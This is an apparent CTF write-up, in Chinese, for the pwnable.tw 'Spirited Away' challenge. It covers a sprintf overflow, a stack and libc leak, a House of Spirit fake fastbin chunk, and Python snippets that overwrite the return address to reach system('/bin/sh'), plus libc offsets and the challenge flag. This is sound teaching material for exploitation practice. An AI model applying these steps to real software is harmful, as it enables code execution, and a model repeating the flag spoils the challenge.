---
tags:
  - house-of-spirit
  - stack-buffer-overflow
  - ret2libc
platform: pwnable.tw
points: 300
arch: i386
libc: glibc-2.23
relro: partial
canary: yes
nx: yes
pie: no
references:
  - https://pwnable.tw/challenge/
description: "off-by-one 长度错误使得可以在栈上伪造 chunk 头，通过 free() 触发 House of Spirit，从而覆盖返回地址。"
proof-of-concept: no
---

# Spirited Away — pwnable.tw (300 pts)

[← 返回 pwnable.tw 挑战索引](README.md)

> `nc chall.pwnable.tw 10204`
>
> Flag: `FLAG{Gue55_the_answer_isn't_always_Y3S}`

## 挑战概览

一个基于 glibc 2.23 的 32 位电影评论调查程序（i386，no PIE，Partial RELRO，NX，Stack Canary）。程序循环询问姓名、年龄、理由和评论。每次填写后，用户可以选择再留一条评论。一个全局计数器记录评论总数。

```bash
checksec:
  Arch:     i386-32-little
  RELRO:    Partial RELRO        # GOT writable
  Stack:    Canary found
  NX:       NX enabled
  PIE:      No PIE (0x8048000)
```

## 程序逻辑（伪代码）

```c
void survey() {
    char sprintf_buf[0x38];     // ebp-0xe8
    uint32_t name_comment_len;  // ebp-0xb0, initialized to 0x3c (60)
    uint32_t reason_len;        // ebp-0xac, initialized to 0x50 (80)
    char reason[0x50];          // ebp-0xa8 .. ebp-0x58
    char comment[0x3c];         // ebp-0x58 .. ebp-0x1c (approx)
    char *name_ptr;             // ebp-0x54 (malloc'd heap pointer)

    name_comment_len = 0x3c;
    reason_len = 0x50;

    while (1) {
        name_ptr = malloc(0x3c);
        read(0, name_ptr, name_comment_len);     // name
        scanf("%d", &age);                         // age
        read(0, reason, reason_len);               // reason
        read(0, comment_buf, name_comment_len);    // comment (reuses name_comment_len!)

        printf("Name: %s\nReason: %s\n...", name_ptr, reason);

        // BUG: sprintf can overflow into name_comment_len
        sprintf(sprintf_buf, "%d comment so far. We will review ...", ++cnt);

        free(name_ptr);

        read(0, &choice, 1);
        if (choice == 'n') return;  // returns to main → exit
    }
}
```

## 漏洞

### V1 — `sprintf` 溢出破坏 `name_comment_len`（主要漏洞，可利用）

**根本原因：** `sprintf_buf` 位于 `ebp-0xe8`，约占 56 字节，而 `name_comment_len` 变量位于 `ebp-0xb0`。sprintf 格式字符串 `"%d comment so far. We will review them as soon as we can"` 有 57 个以上字符。当 `cnt` 从 1 位数增长到 2 位数（count=10）时，NUL 终止符会溢出到 `name_comment_len`，将其设为 **0**。当 `cnt` 达到 3 位数（count=100）时，末尾的 `"...can\0"` 会将 `'n' = 0x6e`（110）写入 `name_comment_len`。

```text
sprintf_buf layout (cnt=100):
  ebp-0xe8: "100 comment so far. We will review them as soon as we can\0"
                                                                    ^
                                                          ebp-0xb0 = 0x6e ('n')
```

**阶段 1（cnt 10–99）：** `name_comment_len = 0` → name 和 comment 的 `read()` 调用消耗 0 字节（实际上被跳过）。age 和 reason 仍正常工作。

**阶段 2（cnt ≥ 100）：** `name_comment_len = 0x6e`（110）→ name 和 comment 的读取长度现在**远大于**原来的 0x3c（60）。comment 缓冲区只有约 60 字节就会到达栈上的 `name_ptr` 变量 → **comment 读取会溢出到 `name_ptr`**。

**影响：** 攻击者可以控制 `name_ptr`（堆指针），它会在下一次迭代中被 `free()` 然后被 `malloc()`。这使 **House of Spirit** 成为可能：让 `name_ptr` 指向栈上的伪造 fastbin chunk，释放它，随后 malloc 会返回一个栈指针 —— 下一次 name 读取便直接写入栈上。

### V2 — `printf("%s", reason)` 泄露栈/libc（可利用）

**根本原因：** `reason` 缓冲区位于 `ebp-0xa8`，通过 `read(0, reason, 0x50)` 读取，但从未写入 NUL 终止符。`printf("Reason: %s", reason)` 会越过 0x50 字节，打印栈上其后的内容。

```text
Stack layout after reason buffer:
  ebp-0xa8: reason[0x50]
  ebp-0x58: ... (comment area / other locals)
  ...
  ebp+0x00: saved_ebp          ← leaked (stack address)
  ebp+0x04: saved_eip = 0x08048908  ← leaked (return into main, constant)
  ebp+0x08: stdout FILE*       ← leaked (libc address)
```

**影响：** 用恰好 0x50 字节填满 reason（不含换行），`%s` 格式会泄露：
- **`saved_ebp`** → 栈地址（用于计算伪造 chunk 的目标地址）
- **`0x08048908`** → 锚定值（survey 返回 main 的返回地址，用于确认对齐）
- **`stdout`（`_IO_2_1_stdout_`）** → libc 地址（减去已知偏移 → libc 基址）

部分解题者用更少的字节填充 reason（例如 56 字节，仅通过 `_IO_file_sync`/`fflush` 残留泄露 libc 指针）以得到更短的泄露，具体取决于实际的栈布局。

### V3 — 栈上的堆指针 → House of Spirit（使能条件）

`name_ptr` 变量位于 `ebp-0x54`，保存着一个由 `malloc` 分配的指针，它在每次迭代中先被 `free()`，然后在下一次迭代开始时再次被 `malloc()`。由于 V1 允许我们通过 comment 溢出覆盖 `name_ptr`，我们可以：

1. 让 `name_ptr` 指向我们在栈上 `reason` 缓冲区中放置的**伪造 fastbin chunk**
2. 随后的 `free(name_ptr)` 会将该伪造 chunk 插入 0x40 fastbin
3. 下一次 `malloc(0x3c)` 返回该栈地址
4. 下一次 `read(0, name_ptr, 0x6e)` 从栈上的伪造 chunk 开始写入最多 110 字节 → 覆盖 `saved_eip`

## 利用流程（所有解法）

每篇解法都遵循相同的基本链路。差异很小（泄露偏移、填充、one_gadget 对比 ret2libc）。

### 步骤 1 — 泄露栈 + libc（第 1 次迭代）

用 0x50 字节（或更短的标记 + 填充）填满 `reason`。回读 `%s` 泄露内容，提取 `saved_ebp`（栈）和 `_IO_2_1_stdout_`（libc）。

```python
# Fill reason fully → leak stack and libc
send_name("A")
send_age("1\n")
send_reason("A" * 0x50)      # no NUL terminator
send_comment("C")
# parse: saved_ebp, return_addr (0x08048908), stdout pointer
```

### 步骤 2 — 溢出 `name_comment_len`（第 2–100 次迭代）

再发送 99 条评论，将 `cnt` 从 1 递增到 100：
- 第 2–10 次迭代：正常（len=0x3c），发送全部四个字段
- 第 11–100 次迭代：len=0（被 NUL 覆盖），name 和 comment 读取被跳过；只需发送 age + reason + choice

```python
for i in range(2, 11):
    send_all_fields("a", "1\n", "x", "c"); send_choice("y")
for i in range(11, 101):
    # len=0: name/comment reads consume nothing
    send_age("1\n"); send_reason("x"); send_choice("y")
# cnt is now 100 → name_comment_len = 0x6e
```

### 步骤 3 — 伪造 Fake Chunk + 重定向 `name_ptr`（第 101 次迭代）

在 `reason` 缓冲区中放置伪造的 0x40 fastbin chunk，并通过现在过大的 comment 读取溢出 `name_ptr`：

```python
# Fake chunk in reason buffer (ebp-0xa8):
#   prev_size=0, size=0x41, data[0x38], next_size=0x41
reason = p32(0) + p32(0x41) + "X"*0x38 + p32(0) + p32(0x41)

# Overflow comment → overwrite name_ptr with address of fake chunk
comment = "Q"*0x54 + p32(fake_chunk_addr)

# Send and answer "y" → free(name_ptr) pushes fake chunk to fastbin
```

### 步骤 4 — 写栈 → ret2libc / one_gadget（第 102 次迭代）

`malloc(0x3c)` 返回栈上的伪造 chunk。name 的 `read()` 现在从伪造 chunk 开始向栈上写入 0x6e 字节，到达 `saved_eip`：

```python
# Overwrite saved_eip with system() and "/bin/sh" argument:
name = "A"*0x4c + p32(system) + p32(junk) + p32(binsh_addr)
send_name(name)
# ... fill remaining fields ...
send_choice("n")  # survey() returns → system("/bin/sh")
```

### 其他收尾方式

| 技术 | 描述 | 使用者 |
|-----------|-------------|---------|
| `ret2libc: system("/bin/sh")` | 经典的 32 位 ret2libc，使用 libc 中的 `/bin/sh` 字符串 | 大多数解法 |
| `one_gadget` | 单个 gadget（例如 `0x3a819`、`0x5f065`）写入 saved_eip | 1006、1727、7905 |
| `ROP → read() → puts(GOT) → system()` | 多阶段 ROP，在运行时泄露 libc 并迁移 | 1913 |
| 栈上的 `"/bin/sh"` | 将 `/bin/sh` 字符串放在栈上，让 `system` 的参数指向它 | 17048 |

## 利用原语汇总

| 原语 | 来源 | 可靠性 |
|-----------|--------|-------------|
| libc 泄露（`_IO_2_1_stdout_`） | V2：`printf("%s", reason)` 无 NUL 终止符 | 确定性 |
| 栈泄露（`saved_ebp`） | V2：同样的 `%s` 泄露 | 确定性 |
| 破坏 `name_comment_len`（0→0x6e） | V1：cnt=100 时的 `sprintf` 溢出 | 确定性 |
| 覆盖 `name_ptr` | V1 使能的 comment 溢出 | 确定性 |
| 伪造 fastbin chunk（House of Spirit） | V3：在 reason 缓冲区伪造 chunk | 确定性 |
| 写栈（覆盖 saved_eip） | malloc 返回栈地址；name 读取覆盖返回地址 | 确定性 |

## 关键栈布局

```text
ebp-0xe8: sprintf_buf[0x38]       ← "%d comment so far..."
ebp-0xb0: name_comment_len        ← overwritten by sprintf NUL/tail
ebp-0xac: reason_len (0x50)
ebp-0xa8: reason[0x50]            ← fake chunk placed here
ebp-0x58: comment/name_ptr area
ebp-0x54: name_ptr (heap)         ← overwritten via comment overflow
  ...
ebp+0x00: saved_ebp               ← leaked via V2
ebp+0x04: saved_eip (0x08048908)  ← overwritten to system() / one_gadget
ebp+0x08: stdout FILE*            ← leaked via V2 (libc anchor)
```

## 偏移（pwnable.tw `libc_32.so.6`，glibc 2.23）

```python
_IO_2_1_stdout_ = 0x1b0d60
system          = 0x3a940
bin_sh          = 0x158e8b
# one_gadgets (from one_gadget tool):
one_gadgets     = [0x3a819, 0x3a81c, 0x5f065, 0x5f066]
```

## 解法文章

| 文件 | 关键技术 | 备注 |
|------|---------------|-------|
| `1006.md` | sprintf 溢出 → House of Spirit → one_gadget | 通过 reason 溢出泄露栈；读取 GOT 获取 libc |
| `1172.md` | sprintf 溢出 → 伪造 chunk → system("/bin/sh") | 代码清晰；单次迭代泄露 |
| `1269.md` | sprintf 溢出 → House of Spirit → one_gadget | 辅助函数详尽；两阶段泄露 |
| `1297.md` | sprintf 溢出 → 伪造 chunk → system+exit+binsh | 完整 ret2libc 并干净退出 |
| `1303.md` | sprintf 溢出 → 伪造 chunk → system | 解析较乱但可用；原始十六进制泄露 |
| `1316.md` | sprintf 溢出 → House of Spirit → system+exit+binsh | 利用脚本清晰，recv 处理得当 |
| `1351.md` | sprintf 溢出 → 伪造 chunk → system | 使用 ntpwn 库 |
| `1384.md` | sprintf 溢出 → 伪造 chunk → system | 极简；使用 fflush 偏移泄露 libc |
| `1689.md` | sprintf 溢出 → 伪造 chunk → system | 在不同偏移用 reason 做两阶段泄露 |
| `1727.md` | sprintf 溢出 → House of Spirit → one_gadget（0x5f065） | 冗长但结构良好 |
| `1803.md` | sprintf 溢出 → 伪造 chunk → system | 用 Ruby 编写 |
| `1913.md` | sprintf 溢出 → ROP 链（read→puts→system） | 多阶段 ROP；运行时通过 puts(GOT) 泄露 libc |
| `10128.md` | sprintf 溢出 → 伪造 chunk → system | 使用正则解析泄露 |
| `10840.md` | sprintf 溢出 → 伪造 chunk → system | 详细，并正确校验 fastbin next-size |
| `11445.md` | sprintf 溢出 → 伪造 chunk → system | 简短；以 `_IO_file_sync` 偏移锚定 libc |
| `11540.md` | sprintf 溢出 → 伪造 chunk → system | 使用 `interactive()` 技巧处理 scanf 缓冲 |
| `13019.md` | sprintf 溢出 → House of Spirit → system | 详细分步，使用 raw_input 暂停 |
| `14032.md` | sprintf 溢出 → 伪造 chunk → system | 不同的 libc 版本偏移（本地 2.27） |
| `14605.md` | sprintf 溢出 → 伪造 chunk → system | 辅助函数清晰 |
| `17048.md` | sprintf 溢出 → House of Spirit → system | 基于 telnetlib 的详细实现；将 "/bin/sh" 放到栈上 |

## 文件

| 文件 | 描述 |
|------|-------------|
| `exp.py` | 可用的利用脚本（基于 socket，不依赖 pwntools） |
| `desc.txt` | 题目描述 |
| `artifacts/spirited_away` | 题目二进制（i386，已 strip） |
| `artifacts/libc_32.so.6` | 远程 libc（glibc 2.23，32 位） |
| `solution/*.md` | 社区解法文章（129 篇） |
